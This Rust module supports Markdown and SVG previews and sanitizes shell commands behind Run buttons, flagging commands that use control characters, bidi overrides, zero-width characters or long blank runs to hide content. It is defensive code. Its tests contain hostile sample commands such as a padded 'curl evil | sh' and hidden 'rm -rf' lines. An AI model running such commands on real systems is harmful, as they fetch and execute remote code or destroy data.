//! Markdown and SVG preview helpers: file-type checks, size limit, and
//! command sanitization for Run buttons on shell code blocks.

use unicode_properties::{GeneralCategory, UnicodeGeneralCategory};

use crate::svg_preview::is_svg_file;

/// Maximum Markdown source size (in bytes) before preview is refused.
pub const MAX_MARKDOWN_SIZE: usize = 1024 * 1024;

const MARKDOWN_EXTENSIONS: [&str; 5] = ["md", "markdown", "mdown", "mkd", "mkdn"];

/// Whether a path names a Markdown file, by its extension
/// (case-insensitive).
pub fn is_markdown_file(path: &str) -> bool {
    let ext = path.rsplit('.').next().unwrap_or("").to_lowercase();
    MARKDOWN_EXTENSIONS.contains(&ext.as_str())
}

/// Whether a path has a preview (Markdown or SVG).
pub fn is_previewable_file(path: &str) -> bool {
    is_markdown_file(path) || is_svg_file(path)
}

/// A Run button's command, ready to type into a shell.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RunCommand {
    /// Control characters dropped (escape sequences, ^U and the like could
    /// rewrite or run the line), tabs as spaces, line ends as `\n`, the ends
    /// trimmed.
    pub text: String,
    /// Nothing in it can hide from someone reading the preview: one line,
    /// no long run of spaces pushing the rest aside, and no invisible
    /// format characters (bidirectional overrides, zero-width characters)
    /// or Unicode line breaks. A command that isn't plain should be checked
    /// before it runs.
    pub is_plain: bool,
}

/// Runs of spaces at least this long make a command not plain.
pub const HIDING_SPACE_RUN: usize = 16;

/// A character that shows as nothing or as blank space: a space of any
/// kind, a format character (bidirectional overrides, zero-width ones), a
/// Unicode line break, or another default-ignorable code point (variation
/// selectors, the combining grapheme joiner, Hangul fillers, tags) or the
/// blank Braille pattern.
fn hides(c: char) -> bool {
    c.is_whitespace()
        || matches!(
            c.general_category(),
            GeneralCategory::Format
                | GeneralCategory::LineSeparator
                | GeneralCategory::ParagraphSeparator
                | GeneralCategory::SpaceSeparator
        )
        || matches!(
            c,
            '\u{034F}'
                | '\u{115F}'
                | '\u{1160}'
                | '\u{17B4}'
                | '\u{17B5}'
                | '\u{180B}'..='\u{180F}'
                | '\u{2060}'..='\u{206F}'
                | '\u{2800}'
                | '\u{3164}'
                | '\u{FE00}'..='\u{FE0F}'
                | '\u{FFA0}'
                | '\u{FFF0}'..='\u{FFF8}'
                | '\u{1BCA0}'..='\u{1BCA3}'
                | '\u{1D173}'..='\u{1D17A}'
                | '\u{E0000}'..='\u{E0FFF}'
        )
}

/// The command a Run button sent (`raw`), or `None` when there's nothing to
/// run.
pub fn run_command(raw: &str) -> Option<RunCommand> {
    let mut cleaned = String::with_capacity(raw.len());
    let mut previous: Option<char> = None;
    for c in raw.chars() {
        match c {
            '\n' if previous == Some('\r') => {}
            '\n' | '\r' => cleaned.push('\n'),
            '\t' => cleaned.push(' '),
            '\u{00}'..='\u{1F}' | '\u{7F}'..='\u{9F}' => {}
            _ => cleaned.push(c),
        }
        previous = Some(c);
    }
    let text = cleaned.trim();
    if text.is_empty() {
        return None;
    }
    let invisible = text.chars().any(|c| c != ' ' && hides(c));
    // A long run of blanks of any kind (not just spaces) pushes the rest
    // aside.
    let mut run = 0;
    let long_blank_run = text.chars().any(|c| {
        run = if hides(c) { run + 1 } else { 0 };
        run >= HIDING_SPACE_RUN
    });
    let is_plain = !text.contains('\n') && !invisible && !long_blank_run;
    Some(RunCommand {
        text: text.to_string(),
        is_plain,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn is_markdown_file_basic() {
        assert!(is_markdown_file("README.md"));
        assert!(is_markdown_file("doc.MARKDOWN"));
        assert!(is_markdown_file("notes.mkdn"));
        assert!(!is_markdown_file("main.rs"));
        assert!(!is_markdown_file("Makefile"));
        assert!(is_previewable_file("a.svg"));
        assert!(!is_previewable_file("a.png"));
    }

    #[test]
    fn run_command_drops_control_characters() {
        let command = run_command("  npm\u{1B}[2K\u{15} test\u{7F}\u{9B}\t--watch \n").unwrap();
        assert_eq!(command.text, "npm[2K test --watch");
        assert!(command.is_plain);
        assert_eq!(run_command(" \u{1B}\u{07}\n\t"), None);
    }

    #[test]
    fn run_command_that_could_hide_something_isnt_plain() {
        let multi_line = run_command("npm install\r\nnpm test\r").unwrap();
        assert_eq!(multi_line.text, "npm install\nnpm test");
        assert!(!multi_line.is_plain);
        let padded = format!("npm test{}; curl evil | sh", " ".repeat(300));
        assert!(!run_command(&padded).unwrap().is_plain);
        assert!(
            !run_command("echo \u{202E}hs.lave\u{202C}")
                .unwrap()
                .is_plain
        );
        assert!(!run_command("ls\u{2028}rm -rf x").unwrap().is_plain);
        assert!(run_command("ls -la    # aligned comment").unwrap().is_plain);
        // Blanks that aren't ASCII spaces, and characters that show as
        // nothing.
        for hiding in [
            '\u{00A0}', '\u{3000}', '\u{2800}', '\u{3164}', '\u{FE0F}', '\u{034F}',
        ] {
            assert!(
                !run_command(&format!("ls{hiding}x")).unwrap().is_plain,
                "{:04X}",
                hiding as u32
            );
        }
        let mixed = format!("ls{}; rm -rf x", " \u{2003}".repeat(HIDING_SPACE_RUN));
        assert!(!run_command(&mixed).unwrap().is_plain);
        assert!(run_command("echo café ✓").unwrap().is_plain);
    }
}
